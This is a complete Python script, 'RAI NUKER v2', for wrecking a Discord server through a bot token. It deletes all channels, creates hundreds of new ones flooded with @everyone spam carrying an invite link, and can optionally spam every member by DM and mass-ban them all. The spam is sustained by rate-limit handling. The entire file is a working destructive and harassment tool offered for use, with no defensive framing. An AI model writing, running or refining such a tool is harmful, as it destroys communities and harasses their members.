import requests, threading, time, random, os, sys
from datetime import datetime

# ============================================
# TERMINAL COLORS & UI
# ============================================
def gradient(text, start, end):
    colors = {
        'red': (255, 0, 0),
        'gold': (255, 215, 0),
        'white': (255, 255, 255),
        'cyan': (0, 255, 255),
        'blue': (0, 0, 255),
        'green': (0, 255, 0),
        'purple': (128, 0, 128),
        'pink': (255, 105, 180),
        'orange': (255, 165, 0)
    }
    sr, sg, sb = colors.get(start, (255, 0, 0))
    er, eg, eb = colors.get(end, (255, 255, 255))
    result = ""
    length = len(text)
    for i, c in enumerate(text):
        if c == ' ':
            result += c
            continue
        p = i / length if length > 1 else 0
        r = int(sr + (er - sr) * p)
        g = int(sg + (eg - sg) * p)
        b = int(sb + (eb - sb) * p)
        result += f"\033[38;2;{r};{g};{b}m{c}"
    return result + "\033[0m"

def center(text, width=80):
    lines = text.split('\n')
    result = []
    for line in lines:
        import re
        clean = re.sub(r'\033\[[0-9;]*m', '', line)
        padding = max(0, (width - len(clean)) // 2)
        result.append(' ' * padding + line)
    return '\n'.join(result)

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    b = [
        "    /$$$$$$   /$$$$$$  /$$$$$$",
        "   /$$__  $$ /$$__  $$|_  $$_/",
        "  | $$  \\ $$| $$  \\ $$  | $$  ",
        "  | $$$$$$$/| $$$$$$$$  | $$  ",
        "  | $$__  $$| $$__  $$  | $$  ",
        "  | $$  \\ $$| $$  | $$  | $$  ",
        "  | $$  | $$| $$  | $$ /$$$$$$",
        "  |__/  |__/|__/  |__/|______/",
        "",
        "     sa ngalan ng TNS ay magiging kalbo ka",
        "         rai luvs u",
        "",
    ]
    for line in b:
        if line.strip():
            print(center(gradient(line, 'red', 'white')))
        else:
            print()
    print()

# ============================================
# SPAM MESSAGE
# ============================================
SPAM_MSG = """# HALA NA BYPASS SECURITY BOT NYO? </3 @here @everyone 

 s/o : kxld sixmai gaman teddy nyawit ninety

 https://discord.gg/EWsmwPY3q
 https://open.spotify.com/track/3FkiGpqqC0Iu7G2gFhgZfa?si=504ded6d7d9b4c43
 https://www.image2url.com/r2/default/gifs/1786269008147-40f7ec39-248e-4f66-be4c-9cf884ecfe17.gif"""

# ============================================
# SETUP
# ============================================
banner()

print()

bot_token = input(gradient(">>> Enter bot token: ", 'cyan', 'blue'))
guild_id = input(gradient(">>> Enter Guild ID: ", 'cyan', 'blue'))
channel_name = input(gradient(">>> Enter base name for new channels: ", 'cyan', 'blue'))
delay = float(input(gradient(">>> Delay between actions (seconds): ", 'cyan', 'blue')))
create_threads = int(input(gradient(">>> How many channel creation threads? ", 'cyan', 'blue')))
dm_enabled = input(gradient(">>> Enable DM spam? [y/n]: ", 'cyan', 'blue')).lower() == "y"
ban_enabled = input(gradient(">>> Enable mass ban? [y/n]: ", 'cyan', 'blue')).lower() == "y"

headers = {
    "Authorization": f"Bot {bot_token}",
    "Content-Type": "application/json"
}

# ============================================
# DELETE EXISTING CHANNELS
# ============================================
def delete_all_channels():
    print(gradient("\n[*] Deleting all existing channels...\n", 'gold', 'white'))
    r = requests.get(f"https://discord.com/api/v10/guilds/{guild_id}/channels", headers=headers)
    if r.status_code == 200:
        for channel in r.json():
            channel_id = channel["id"]
            del_res = requests.delete(f"https://discord.com/api/v10/channels/{channel_id}", headers=headers)
            if del_res.status_code in [200, 204]:
                print(gradient(f"[+] Deleted channel: {channel['name']}", 'green', 'white'))
            elif del_res.status_code == 429:
                retry = del_res.json().get("retry_after", 1)
                print(gradient(f"[!] Rate limited. Waiting {retry}s", 'orange', 'white'))
                time.sleep(retry)
    else:
        print(gradient(f"[!] Failed to fetch channels: {r.text}", 'red', 'white'))

# ============================================
# CREATE CHANNEL + SPAM (MODIFIED TO CREATE 100 CHANNELS)
# ============================================
def create_and_ping():
    channels_created = 0
    while channels_created < 100:  # Changed to create exactly 100 channels per thread
        name = f"{channel_name}-{random.randint(1000,9999)}"
        payload = {"name": name, "type": 0}
        r = requests.post(f"https://discord.com/api/v10/guilds/{guild_id}/channels", headers=headers, json=payload)
        if r.status_code == 201:
            new_channel_id = r.json()["id"]
            channels_created += 1
            print(gradient(f"[+] Created channel: {name} ({channels_created}/100)", 'green', 'white'))
            for i in range(10):
                msg = {"content": SPAM_MSG}
                ping_res = requests.post(f"https://discord.com/api/v10/channels/{new_channel_id}/messages", headers=headers, json=msg)
                if ping_res.status_code == 429:
                    retry = ping_res.json().get("retry_after", 1)
                    print(gradient(f"[!] Rate limited. Waiting {retry}s", 'orange', 'white'))
                    time.sleep(retry)
                elif ping_res.status_code in [200, 204]:
                    print(gradient(f"[+] Spammed #{name} ({i+1}/10)", 'cyan', 'white'))
                time.sleep(0.3)
        elif r.status_code == 429:
            retry = r.json().get("retry_after", 1)
            print(gradient(f"[!] Rate limited on create. Waiting {retry}s", 'orange', 'white'))
            time.sleep(retry)
        else:
            print(gradient(f"[!] Failed to create: {r.text}", 'red', 'white'))
        time.sleep(delay)
    
    print(gradient(f"[+] Thread finished: Created 100 channels", 'green', 'white'))

# ============================================
# DM ALL MEMBERS
# ============================================
def dm_all_members():
    print(gradient("\n[*] DMing all server members...\n", 'gold', 'white'))
    r = requests.get(f"https://discord.com/api/v10/guilds/{guild_id}/members?limit=1000", headers=headers)
    if r.status_code == 200:
        for member in r.json():
            uid = member["user"]["id"]
            try:
                dm_res = requests.post("https://discord.com/api/v10/users/@me/channels", headers=headers, json={"recipient_id": uid})
                if dm_res.status_code == 200:
                    dm_channel = dm_res.json()["id"]
                    for i in range(5):
                        msg_res = requests.post(f"https://discord.com/api/v10/channels/{dm_channel}/messages", headers=headers, json={"content": SPAM_MSG})
                        if msg_res.status_code in [200, 204]:
                            print(gradient(f"[+] DMed {member['user']['username']} ({i+1}/5)", 'green', 'white'))
                        elif msg_res.status_code == 429:
                            retry = msg_res.json().get("retry_after", 1)
                            print(gradient(f"[!] Rate limited on DM. Waiting {retry}s", 'orange', 'white'))
                            time.sleep(retry)
                        time.sleep(0.3)
            except Exception as e:
                print(gradient(f"[!] Failed to DM {uid}: {e}", 'red', 'white'))
    else:
        print(gradient("[!] Could not fetch member list", 'red', 'white'))

# ============================================
# MASS BAN
# ============================================
def mass_ban():
    print(gradient("\n[*] Starting mass ban on all server members...\n", 'gold', 'white'))
    r = requests.get(f"https://discord.com/api/v10/guilds/{guild_id}/members?limit=1000", headers=headers)
    if r.status_code == 200:
        for member in r.json():
            uid = member["user"]["id"]
            try:
                ban = requests.put(f"https://discord.com/api/v10/guilds/{guild_id}/bans/{uid}", headers=headers, json={"delete_message_days": 1, "reason": "RAI NUKER"})
                if ban.status_code in [200, 204]:
                    print(gradient(f"[+] Banned: {member['user']['username']} ({uid})", 'red', 'white'))
                elif ban.status_code == 429:
                    retry = ban.json().get("retry_after", 1)
                    print(gradient(f"[!] Rate limited on ban. Waiting {retry}s", 'orange', 'white'))
                    time.sleep(retry)
                else:
                    print(gradient(f"[!] Failed to ban {uid}: {ban.text}", 'red', 'white'))
            except Exception as e:
                print(gradient(f"[!] Error banning {uid}: {e}", 'red', 'white'))
            time.sleep(0.3)
    else:
        print(gradient("[!] Could not fetch member list for bans", 'red', 'white'))

# ============================================
# EXECUTION
# ============================================
print(gradient("\n" + "=" * 55, 'red', 'white'))
print(gradient("  STARTING RAI NUKER v2", 'gold', 'white'))
print(gradient("  rai luvs u", 'pink', 'white'))
print(gradient("=" * 55, 'red', 'white'))
print()

delete_all_channels()

print(gradient(f"\n[*] Starting {create_threads} channel creation threads (100 channels each)...\n", 'gold', 'white'))
for _ in range(create_threads):
    threading.Thread(target=create_and_ping, daemon=True).start()

if dm_enabled:
    threading.Thread(target=dm_all_members, daemon=True).start()

if ban_enabled:
    threading.Thread(target=mass_ban, daemon=True).start()

print(gradient("\n" + "=" * 55, 'gold', 'white'))
print(gradient("  RAI NUKER v2 IS RUNNING", 'green', 'white'))
print(gradient("  Press ENTER to stop", 'red', 'white'))
print(gradient("=" * 55, 'gold', 'white'))
print()

input()

print(gradient("\n[*] Stopping RAI NUKER v2...", 'red', 'white'))
print(gradient("[+] rai luvs u", 'pink', 'white')) 